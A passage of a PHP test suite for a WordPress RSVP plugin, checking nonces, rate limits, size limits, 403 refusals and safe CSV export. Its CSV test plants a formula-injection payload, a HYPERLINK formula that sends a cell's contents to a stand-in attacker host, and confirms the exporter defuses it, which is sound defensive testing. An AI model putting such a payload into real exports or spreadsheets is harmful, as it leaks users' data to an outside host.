	$ex_url = $form->redirect_url( $form->submit( RsvpFixtures::post_data( $lim, 'stale@example.com', [ '_skm_rsvp_nonce' => 'deadbeef00' ] ) ) );
	$nn_url = $form->redirect_url( $form->submit( [ 'skm_rsvp_action' => 'skm_rsvp' ] ) );
	$t->check( 'honeypot, expired and nonce-less POSTs write no wp_options rows', $transients() === $before );
	$t->check( '... and carry a fixed word, not a token', strpos( $hp_url, 'skm_rsvp=check' ) !== false && strpos( $ex_url, 'skm_rsvp=expired' ) !== false && strpos( $nn_url, 'skm_rsvp=expired' ) !== false, "$hp_url | $ex_url | $nn_url" );
	$_GET    = [ 'skm_rsvp' => 'check' ];
	$hp_html = $form->render( $lim );
	$_GET    = [ 'skm_rsvp' => 'expired' ];
	$ex_html = $form->render( $lim );
	$_GET    = [];
	$t->check( 'the fixed words show their error (role=alert), never success', strpos( $notice( $hp_html ), 'check the form' ) !== false && strpos( $notice( $ex_html ), 'expired' ) !== false && strpos( $hp_html . $ex_html, 'is-success' ) === false && strpos( $hp_html, 'role="alert"' ) !== false );
	$ok_url = $form->redirect_url( $form->submit( RsvpFixtures::post_data( $lim, 'tok@example.com' ) ) );
	$t->check( 'a submission past the nonce still gets a one-time token', $transients() === $before + 1 && (bool) preg_match( '/[?&]skm_rsvp=[A-Za-z0-9]{32}$/', $ok_url ) );

	$t->section( 'Long date lists are bounded (F03)' );
	$dfirst = RsvpFixtures::at( '+1 days', '18:00:00' );
	$daily  = $fx->event( [
		'start_at'             => $dfirst,
		'end_at'               => RsvpFixtures::at( '+1 days', '19:00:00' ),
		'recurrence_enabled'   => true,
		'recurrence_frequency' => 'daily',
		'recurrence_interval'  => 1,
		'recurrence_end_mode'  => 'never',
		'rsvp_scope'           => 'occurrence',
		'rsvp_capacity'        => 1,
	], 'publish', 'Daily Class' );
	$all  = ( new RsvpEligibility() )->event( $daily )['sessions'];
	$html = $form->render( $daily );
	$t->check( 'a daily class lists the next 12 dates (of ' . count( $all ) . ') and says more follow', count( $all ) > 300 && substr_count( $html, 'type="radio"' ) === 12 && strpos( $html, 'class="skm-rsvp-more"' ) !== false && strlen( $html ) < 20000, strlen( $html ) . ' bytes' );
	$_GET = [ 'skm_occ' => $all[40]['date'] ];
	$html = $form->render( $daily );
	$_GET = [];
	$t->check( 'a later ?skm_occ date is still listed and preselected', substr_count( $html, 'type="radio"' ) === 13 && (bool) preg_match( '/value="' . $all[40]['date'] . '" required checked/', $html ) );
	$t->check( 'any open date is still accepted on submit', $repo->register( $daily, $all[100]['date'], 'Later', 'later@example.com' )['result'] === R::SAVED );
	foreach ( array_slice( $all, 0, 12 ) as $i => $s ) {
		$repo->register( $daily, $s['date'], "P$i", "p$i@example.com" );
	}
	$html = $form->render( $daily );
	$t->check( 'when the first 12 are full the list continues to a date with room', substr_count( $html, 'type="radio"' ) === 13 && substr_count( $html, 'required disabled' ) === 12 );

	$t->section( 'Plain-text email decodes entities' );
	$old_name = get_option( 'blogname' );
	update_option( 'blogname', 'Tom & Jerry Club' );
	$amp = $fx->event( [], 'publish', "Rock & Roll: Don't Miss It" );
	$fx->reset_counts();
	$form->submit( RsvpFixtures::post_data( $amp, 'amp@example.com' ) );
	update_option( 'blogname', $old_name );
	[ , $subj, $body ] = $fx->mail_log[0] ?? [ '', '', '' ];
	$t->check( 'subject has the title as text', $subj === "You are registered: Rock & Roll: Don\u{2019}t Miss It", $subj );
	$t->check( 'body has no HTML entities (title, site name)', strpos( $body, '&#' ) === false && strpos( $body, '&amp;' ) === false && strpos( $body, 'Tom & Jerry Club' ) !== false && strpos( $body, "Rock & Roll: Don\u{2019}t Miss It" ) !== false );

	// ------------------------------------------------------------ final verification fixes
	$t->section( 'Question keys never depend on position (F01/F07)' );
	$admin_user = (int) wp_insert_user( [ 'user_login' => 'rsvp_admin_' . wp_generate_password( 6, false ), 'user_pass' => wp_generate_password(), 'role' => 'administrator' ] );
	$qs   = [
		[ 'label' => 'Страна', 'type' => 'text', 'choices' => '', 'required' => false ],
		[ 'label' => 'Город', 'type' => 'text', 'choices' => '', 'required' => false ],
		[ 'label' => 'Phone', 'type' => 'text', 'choices' => '', 'required' => false ],
		[ 'label' => 'Phone?', 'type' => 'text', 'choices' => '', 'required' => false ],
	];
	$qev  = $fx->event( [ 'rsvp_fields' => $qs ], 'publish', 'Questions' );
	$keys = array_column( $form->fields_for( $qev ), 'key', 'label' );
	$t->check( 'every question has its own key, none positional', count( array_unique( $keys ) ) === 4 && preg_grep( '/^field_/', $keys ) === [], wp_json_encode( $keys, JSON_UNESCAPED_UNICODE ) );
	$o = $form->submit( RsvpFixtures::post_data( $qev, 'olga@example.com', [ 'skm_rsvp_f_' . $keys['Страна'] => 'Россия', 'skm_rsvp_f_' . $keys['Город'] => 'Москва', 'skm_rsvp_f_' . $keys['Phone'] => '111', 'skm_rsvp_f_' . $keys['Phone?'] => '222' ] ) );
	$fx->update( $qev, [ 'rsvp_fields' => array_reverse( $qs ) ] );
	wp_update_post( [ 'ID' => $qev ] );
	$csv_by = static function ( array $csv, string $email ): array {
		$i = array_search( $email, array_column( $csv, 1 ), true );
		return $i === false ? [] : array_combine( $csv[0], $csv[ $i ] );
	};
	$cells = $csv_by( ( new RsvpAdmin( $repo ) )->csv_rows( $qev ), 'olga@example.com' );
	$t->check( 'after reordering, every answer stays under its own question (CSV)', $o['code'] === R::SAVED && ( $cells['Страна'] ?? '' ) === 'Россия' && ( $cells['Город'] ?? '' ) === 'Москва' && ( $cells['Phone'] ?? '' ) === '111' && ( $cells['Phone?'] ?? '' ) === '222', wp_json_encode( $cells, JSON_UNESCAPED_UNICODE ) );

	// Rows saved before 1.9 hold such answers under 'field_N' (N = position then).
	$lev = $fx->event( [ 'rsvp_fields' => array_slice( $qs, 0, 2 ) ], 'publish', 'Legacy Questions' );
	$ago = static fn( int $hours ): string => gmdate( 'Y-m-d H:i:s', strtotime( current_time( 'mysql' ) . ' UTC' ) - $hours * HOUR_IN_SECONDS );
	$wpdb->update( $wpdb->posts, [ 'post_modified' => $ago( 2 ), 'post_modified_gmt' => get_gmt_from_date( $ago( 2 ) ) ], [ 'ID' => $lev ] );
	clean_post_cache( $lev );
	foreach ( [ 'before@example.com' => 3, 'after@example.com' => 1 ] as $em => $hours ) {
		$wpdb->insert( $table, [ 'event_id' => $lev, 'occurrence_key' => '', 'full_name' => 'Legacy', 'email' => $em, 'status' => R::STATUS_CONFIRMED, 'fields' => wp_json_encode( [ 'field_0' => 'Россия', 'field_1' => 'Москва' ] ), 'source' => 'site', 'created_at' => $ago( $hours ) ] );
	}
	$csv = ( new RsvpAdmin( $repo ) )->csv_rows( $lev );
	$aft = $csv_by( $csv, 'after@example.com' );
	$bef = $csv_by( $csv, 'before@example.com' );
	$t->check( 'a pre-1.9 row created after the event was last saved: field_N under the N-th question', ( $aft['Страна'] ?? '' ) === 'Россия' && ( $aft['Город'] ?? '' ) === 'Москва' && ( $aft['other_answers'] ?? null ) === '', wp_json_encode( $aft, JSON_UNESCAPED_UNICODE ) );
	$t->check( 'one created before: under "other answers", never under a question', ( $bef['Страна'] ?? null ) === '' && ( $bef['Город'] ?? null ) === '' && ( $bef['other_answers'] ?? '' ) === "field_0: Россия\nfield_1: Москва", wp_json_encode( $bef, JSON_UNESCAPED_UNICODE ) );
	$fx->update( $lev, [ 'rsvp_fields' => array_reverse( array_slice( $qs, 0, 2 ) ) ] );
	wp_update_post( [ 'ID' => $lev ] );
	$aft = $csv_by( ( new RsvpAdmin( $repo ) )->csv_rows( $lev ), 'after@example.com' );
	$t->check( 'after the questions are reordered (event saved), both legacy rows are "other answers"', ( $aft['Страна'] ?? null ) === '' && ( $aft['Город'] ?? null ) === '' && ( $aft['other_answers'] ?? '' ) === "field_0: Россия\nfield_1: Москва", wp_json_encode( $aft, JSON_UNESCAPED_UNICODE ) );
	wp_set_current_user( $admin_user );
	$_GET = [ 'event' => (string) $lev ];
	ob_start();
	( new RsvpAdmin( $repo ) )->render();
	$screen = (string) ob_get_clean();
	$_GET = [];
	$t->check( 'the staff screen shows them in an "Other answers" column', strpos( $screen, '<th scope="col">Other answers</th>' ) !== false && strpos( $screen, 'field_0: Россия<br>field_1: Москва' ) !== false );
	wp_set_current_user( 0 );

	$t->section( 'CSV: UTF-8 BOM; every cell guarded, header included (F07)' );
	$xev = $fx->event( [ 'rsvp_fields' => [ [ 'label' => '=HYPERLINK("http://evil.example/?d="&B2,"Click")', 'type' => 'text', 'choices' => '', 'required' => false ], [ 'label' => '@SUM(1+1)', 'type' => 'text', 'choices' => '', 'required' => false ] ] ], 'publish', 'Zoë – Formula' );
	$xk  = array_column( $form->fields_for( $xev ), 'key' );
	$form->submit( RsvpFixtures::post_data( $xev, 'zoe@example.com', [ 'skm_rsvp_name' => 'Zoë', 'skm_rsvp_f_' . $xk[0] => '=1+1', 'skm_rsvp_f_' . $xk[1] => '-2' ] ) );
	$h = fopen( 'php://memory', 'w+' );
	RsvpAdmin::write_csv( $h, ( new RsvpAdmin( $repo ) )->csv_rows( $xev ) );
	rewind( $h );
	$raw = (string) stream_get_contents( $h );
	fclose( $h );
	$t->check( 'starts with a UTF-8 byte-order mark (Excel reads it as UTF-8)', strpos( $raw, "\xEF\xBB\xBF" ) === 0 );
	$parsed = array_map( static fn( $l ) => str_getcsv( $l, ',', '"', '' ), array_filter( explode( "\n", substr( $raw, 3 ) ) ) );
	$cells  = array_merge( ...$parsed );
	$t->check( 'no cell starts a formula, the header row included', count( $parsed ) === 2 && array_filter( $cells, static fn( $c ) => (bool) preg_match( '/^[=+\-@\t\r]/', (string) $c ) ) === [] && in_array( "'=HYPERLINK(\"http://evil.example/?d=\"&B2,\"Click\")", $parsed[0], true ) && in_array( "'=1+1", $parsed[1], true ), wp_json_encode( $parsed ) );

	$t->section( 'A refused export or staff screen is 403, not 500 (F07)' );
	$roles = [];
	foreach ( [ 'author', 'editor' ] as $role ) {
		$roles[ $role ] = (int) wp_insert_user( [ 'user_login' => 'rsvp_x' . $role . '_' . wp_generate_password( 6, false ), 'user_pass' => wp_generate_password(), 'role' => $role ] );
	}
	$die  = static fn() => static function ( $message, $title = '', $args = [] ): void {
		throw new RuntimeException( (string) ( is_array( $args ) && isset( $args['response'] ) ? $args['response'] : 500 ) );
	};
	$deny = static fn( $caps, $cap, $uid, $args ) => ( $cap === 'edit_post' && (int) ( $args[0] ?? 0 ) === $xev ) ? [ 'do_not_allow' ] : $caps;
	add_filter( 'wp_die_handler', $die, PHP_INT_MAX );
	$status = static function ( callable $fn ): string {
		ob_start();
		try {
			$fn();
			return 'no wp_die';
		} catch ( RuntimeException $e ) {
			return $e->getMessage();
		} finally {
			ob_end_clean();
		}
	};
	wp_set_current_user( $roles['author'] );
	$_GET     = [ 'event' => (string) $xev ];
	$_REQUEST = [ '_wpnonce' => wp_create_nonce( 'skm_rsvp_export' ) ];
	$codes    = [ 'author export' => $status( [ new RsvpAdmin( $repo ), 'export' ] ), 'author screen' => $status( [ new RsvpAdmin( $repo ), 'render' ] ) ];
	wp_set_current_user( $roles['editor'] );
	$_REQUEST = [ '_wpnonce' => wp_create_nonce( 'skm_rsvp_export' ) ];
	add_filter( 'map_meta_cap', $deny, 10, 4 );
	$codes['editor, event not editable'] = $status( [ new RsvpAdmin( $repo ), 'export' ] );
	remove_filter( 'map_meta_cap', $deny, 10 );
	remove_filter( 'wp_die_handler', $die, PHP_INT_MAX );
	$_GET     = [];
	$_REQUEST = [];
	wp_set_current_user( 0 );
	$t->check( 'every refusal answers 403', $codes === [ 'author export' => '403', 'author screen' => '403', 'editor, event not editable' => '403' ], wp_json_encode( $codes ) );

	$t->section( 'Size limits: refused, never cut short (F04)' );
	$sev  = $fx->event( [ 'rsvp_fields' => [
		[ 'label' => 'Note', 'type' => 'textarea', 'choices' => '', 'required' => false ],
		[ 'label' => 'Company', 'type' => 'text', 'choices' => '', 'required' => false ],
		[ 'label' => 'Work email', 'type' => 'email', 'choices' => '', 'required' => false ],
	] ], 'publish', 'Limits' );
	$html = $form->render( $sev );
	$t->check( 'the form states every limit (maxlength)', (bool) preg_match( '/name="skm_rsvp_name"[^>]*maxlength="200"/', $html ) && (bool) preg_match( '/name="skm_rsvp_email"[^>]*maxlength="200"/', $html )
		&& (bool) preg_match( '/name="skm_rsvp_f_note"[^>]*maxlength="5000"/', $html ) && (bool) preg_match( '/name="skm_rsvp_f_company"[^>]*maxlength="500"/', $html ) && (bool) preg_match( '/name="skm_rsvp_f_workemail"[^>]*maxlength="500"/', $html ) );
	$over = [
		'name'      => [ 'skm_rsvp_name' => str_repeat( 'n', 201 ) ],
		'email'     => [ 'skm_rsvp_email' => str_repeat( 'e', 189 ) . '@example.com' ],
		'f_note'    => [ 'skm_rsvp_f_note' => str_repeat( 'x', 5001 ) ],
		'f_company' => [ 'skm_rsvp_f_company' => str_repeat( 'c', 501 ) ],
	];
	foreach ( $over as $field => $extra ) {
		$fx->reset_counts();
		$o    = $form->submit( RsvpFixtures::post_data( $sev, 'long-' . $field . '@example.com', $extra ) );
		$page = $after( $o, $sev );
		$t->check( "over-long $field: invalid, field marked, message, nothing stored or mailed", $o['code'] === R::INVALID && $o['reason'] === 'long' && $o['fields'] === [ $field ]
			&& strpos( $notice( $page ), 'too long' ) !== false && substr_count( $page, 'aria-invalid="true"' ) === 1 && $fx->rows( $sev ) === [] && $fx->mails === 0, wp_json_encode( [ $o['reason'], $o['fields'], $notice( $page ) ] ) );
	}
	$o   = $form->submit( RsvpFixtures::post_data( $sev, 'max@example.com', [ 'skm_rsvp_name' => str_repeat( 'n', 200 ), 'skm_rsvp_f_note' => str_repeat( 'x', 5000 ), 'skm_rsvp_f_company' => str_repeat( 'c', 500 ) ] ) );
	$row = $repo->find( $sev, '', 'max@example.com' );
	$t->check( 'at the limits: saved whole', $o['code'] === R::SAVED && $row && mb_strlen( $row->full_name ) === 200 && strlen( json_decode( $row->fields, true )['note'] ) === 5000 && strlen( json_decode( $row->fields, true )['company'] ) === 500 );
	$o = $form->submit( RsvpFixtures::post_data( $sev, 'crlf@example.com', [ 'skm_rsvp_f_note' => str_repeat( "abc\r\n", 1000 ) . 'abcd' ] ) );
	$t->check( 'a line break counts once, as the browser counts it (4,004 typed, 5,004 sent as CR LF)', $o['code'] === R::SAVED );

	$t->section( 'At most 3 confirmations per address per day (F04)' );
	$fx->reset_counts();
	$open_dates = array_slice( ( new RsvpEligibility() )->event( $daily )['sessions'], 20, 6 );
	$other_date = array_pop( $open_dates );
	$codes      = [];
	$texts      = [];
	foreach ( $open_dates as $s ) {
		$o       = $form->submit( RsvpFixtures::post_data( $daily, 'Victim@Example.com', [ 'skm_rsvp_date' => $s['date'] ] ) );
		$codes[] = $o['code'];
		$texts[] = preg_replace( '/ on .*/', '', $notice( $after( $o, $daily ) ) );
	}
	$mail_status = array_map( static fn( $s ) => $repo->find( $daily, $s['key'], 'victim@example.com' )->mail_status ?? '', $open_dates );
	$t->check( 'five dates: all saved, three emails, then mail_status "throttled"', $codes === array_fill( 0, 5, R::SAVED ) && $fx->mails === 3 && $mail_status === [ 'sent', 'sent', 'sent', 'throttled', 'throttled' ], wp_json_encode( [ $fx->mails, $mail_status ] ) );
	$t->check( 'the visitor sees the same neutral thank-you either way', count( array_unique( $texts ) ) === 1 && strpos( $texts[0], 'Thank you' ) === 0, wp_json_encode( $texts ) );
	$csv = ( new RsvpAdmin( $repo ) )->csv_rows( $daily );
	$t->check( 'staff see it (CSV email_sent "throttled")', in_array( 'throttled', array_column( $csv, array_search( 'email_sent', $csv[0], true ) ), true ) );
	$o = $form->submit( RsvpFixtures::post_data( $daily, 'someone-else@example.com', [ 'skm_rsvp_date' => $other_date['date'] ] ) );
	$t->check( 'another address is not affected', $o['code'] === R::SAVED && $fx->mails === 4 );
	$t->check( 'the limits are kept under hashed buckets (no address stored)', count( $fx->limit_buckets() ) === 2
		&& ! array_filter( $fx->limit_buckets(), static fn( $b ) => stripos( $b, 'victim' ) !== false || stripos( $b, 'example' ) !== false || strpos( $b, '127.0.0.1' ) !== false )
		&& (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->options} WHERE option_name LIKE '%victim%' OR option_name LIKE '%example%'" ) === 0 );

	$t->section( 'At most 10 submissions per 10 minutes per client address (F04, F11)' );
	$fx->reset_counts();
	$tev   = $fx->event( [], 'publish', 'Throttle' );
	$codes = [];
	for ( $i = 1; $i <= 10; $i++ ) {
		$codes[] = $form->submit( RsvpFixtures::post_data( $tev, "client$i@example.com" ), '203.0.113.7' )['code'];
	}
	$before = $transients();
	$o      = $form->submit( RsvpFixtures::post_data( $tev, 'client11@example.com' ), '203.0.113.7' );
	$url    = $form->redirect_url( $o );
	$page   = $after( $o, $tev );
	$t->check( 'ten pass; the eleventh is refused and writes nothing', $codes === array_fill( 0, 10, R::SAVED ) && $o['code'] === R::INVALID && $o['reason'] === 'wait' && count( $fx->rows( $tev ) ) === 10 && $fx->mails === 10 && $transients() === $before );
	$t->check( '... with a clear "please wait" message (a fixed word, no token)', strpos( $url, 'skm_rsvp=wait' ) !== false && strpos( $notice( $page ), 'Too many attempts' ) !== false && strpos( $page, 'role="alert"' ) !== false, $notice( $page ) );
	$t->check( 'another client address is not affected', $form->submit( RsvpFixtures::post_data( $tev, 'client12@example.com' ), '198.51.100.1' )['code'] === R::SAVED );
	$t->check( 'no client address in wp_options', (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->options} WHERE option_name LIKE '%203.0.113%' OR option_name LIKE '%198.51.100%'" ) === 0 );

	$t->section( 'The limits expire, and fail closed when they cannot be checked (review R01)' );
	$fx->clear_limits();
	$fx->reset_counts();
	$limits = RsvpTable::limits_table_name();
	// Uses older than the window no longer count.
	foreach ( range( 1, 3 ) as $i ) {
		$wpdb->insert( $limits, [ 'bucket' => 'm:' . wp_hash( 'expired@example.com' ), 'hit_at' => time() - DAY_IN_SECONDS - 60 ] );
	}
	$t->check( 'expired uses free the allowance again', $repo->reserve( 'm', 'expired@example.com', 3, DAY_IN_SECONDS ) === true );
	// Storage failure: the limit table cannot be read.
	$wpdb->query( "RENAME TABLE {$limits} TO {$limits}_away" );
	$fev = $fx->event( [], 'publish', 'Limiter down' );
	$o   = $form->submit( RsvpFixtures::post_data( $fev, 'down1@example.com' ), '192.0.2.10' );
	$t->check( 'limiter storage down: the submission is refused ("please wait") and nothing is stored', $o['code'] === R::INVALID && $o['reason'] === 'wait' && count( $fx->rows( $fev ) ) === 0 );
	$o   = $form->submit( RsvpFixtures::post_data( $fev, 'down2@example.com' ), '' );
	$row = $repo->find( $fev, '', 'down2@example.com' );
	$t->check( 'limiter storage down after a save: the registration stays, no email is risked, mail_status "unchecked"', $o['code'] === R::SAVED && $row && $row->mail_status === R::MAIL_UNCHECKED && $fx->mails === 0, wp_json_encode( [ $o['code'], $row->mail_status ?? null, $fx->mails ] ) );
	$wpdb->query( "RENAME TABLE {$limits}_away TO {$limits}" );
	$t->check( 'staff see why ("could not be checked")', in_array( R::MAIL_UNCHECKED, array_column( ( new RsvpAdmin( $repo ) )->csv_rows( $fev ), array_search( 'email_sent', ( new RsvpAdmin( $repo ) )->csv_rows( $fev )[0], true ) ), true ) );
	// Lock held elsewhere longer than the wait: refused, not let through.
	$holder = new \wpdb( DB_USER, DB_PASSWORD, DB_NAME, DB_HOST );
	$holder->get_var( $holder->prepare( 'SELECT GET_LOCK(%s, 0)', 'skm_rl_' . md5( DB_NAME . '|' . $limits . '|c:' . wp_hash( '192.0.2.11' ) ) ) );
	$o = $form->submit( RsvpFixtures::post_data( $fev, 'locked@example.com' ), '192.0.2.11' );
	$holder->get_var( 'SELECT RELEASE_ALL_LOCKS()' );
	$holder->close();
	$t->check( 'limiter lock unavailable: refused ("please wait"), nothing stored', $o['code'] === R::INVALID && $o['reason'] === 'wait' && ! $repo->find( $fev, '', 'locked@example.com' ) );
	$fx->clear_limits();

	$t->section( 'One-time tokens only for what a fixed word cannot say (F11)' );
	$base   = [ 'event' => $lim, 'date' => '', 'reason' => '', 'fields' => [], 'id' => 7 ];
	$before = $transients();
	$words  = [];
	foreach ( [ R::CLOSED => '', R::FULL => '', R::STORAGE_ERROR => 'busy', R::INVALID => 'session' ] as $code => $reason ) {
		parse_str( (string) parse_url( $form->redirect_url( [ 'code' => $code, 'reason' => $reason ] + $base ), PHP_URL_QUERY ), $q );
		$words[] = $q['skm_rsvp'] ?? '';
	}
	$t->check( 'closed / full / storage error / unknown date: fixed words, no rows written', $words === [ 'closed', 'full', 'error', 'session' ] && $transients() === $before, wp_json_encode( $words ) );
	$_GET = [ 'skm_rsvp' => 'closed' ];
	$t->check( 'a fixed word shows its message', strpos( $notice( $form->render( $lim ) ), 'registration for this event is closed' ) !== false );
	$_GET = [];
	parse_str( (string) parse_url( $form->redirect_url( [ 'code' => R::SAVED ] + $base ), PHP_URL_QUERY ), $q );
	$kept = get_transient( 'skm_rsvp_o_' . ( $q['skm_rsvp'] ?? '' ) );
	$t->check( 'a stored outcome holds no row id or personal data', is_array( $kept ) && array_keys( $kept ) === [ 'code', 'event', 'date', 'reason', 'fields' ] && $transients() === $before + 1, wp_json_encode( $kept ) );

	$t->section( 'The page never counts places out (no registered-or-not oracle) (F04/F07)' );
	$pev  = $fx->event( [ 'rsvp_capacity' => 50 ], 'publish', 'Sensitive' );
	$repo->register( $pev, '', 'Registered', 'registered@example.com' );
	$p0 = $form->render( $pev );
	$form->submit( RsvpFixtures::post_data( $pev, 'registered@example.com' ) );
	$p1 = $form->render( $pev );
	$form->submit( RsvpFixtures::post_data( $pev, 'not-yet@example.com' ) );
	$p2 = $form->render( $pev );
	$t->check( 'plenty of room: the page is identical before, after a duplicate, after a new place', $p0 === $p1 && $p1 === $p2 && strpos( $p0, 'skm-rsvp-remaining' ) === false );
	$nev = $fx->event( [ 'rsvp_capacity' => 12 ], 'publish', 'Nearly full' );
	$repo->register( $nev, '', 'A', 'a@example.com' );
	$repo->register( $nev, '', 'B', 'b@example.com' );
	$p0 = $form->render( $nev );
	$form->submit( RsvpFixtures::post_data( $nev, 'a@example.com' ) );
	$p1 = $form->render( $nev );
	$form->submit( RsvpFixtures::post_data( $nev, 'c@example.com' ) );
	$p2 = $form->render( $nev );
	$t->check( 'a few left: the same "only a few places left" before and after either', $p0 === $p1 && $p1 === $p2 && strpos( $p0, 'Only a few places left.' ) !== false && ! preg_match( '/\d+ places?/', $p0 ) );
	$html = $form->render( $daily );
	$t->check( 'per date: "(only a few places left)", never a count', strpos( $html, '(only a few places left)' ) !== false && ! preg_match( '/\(\d+ places? left\)/', $html ) );

	require_once ABSPATH . 'wp-admin/includes/user.php';
	foreach ( array_merge( [ $admin_user ], array_values( $roles ) ) as $uid ) {
		wp_delete_user( $uid );
	}
} finally {
	$_GET = [];
	wp_set_current_user( 0 );
	$fx->cleanup();
}

$t->done();
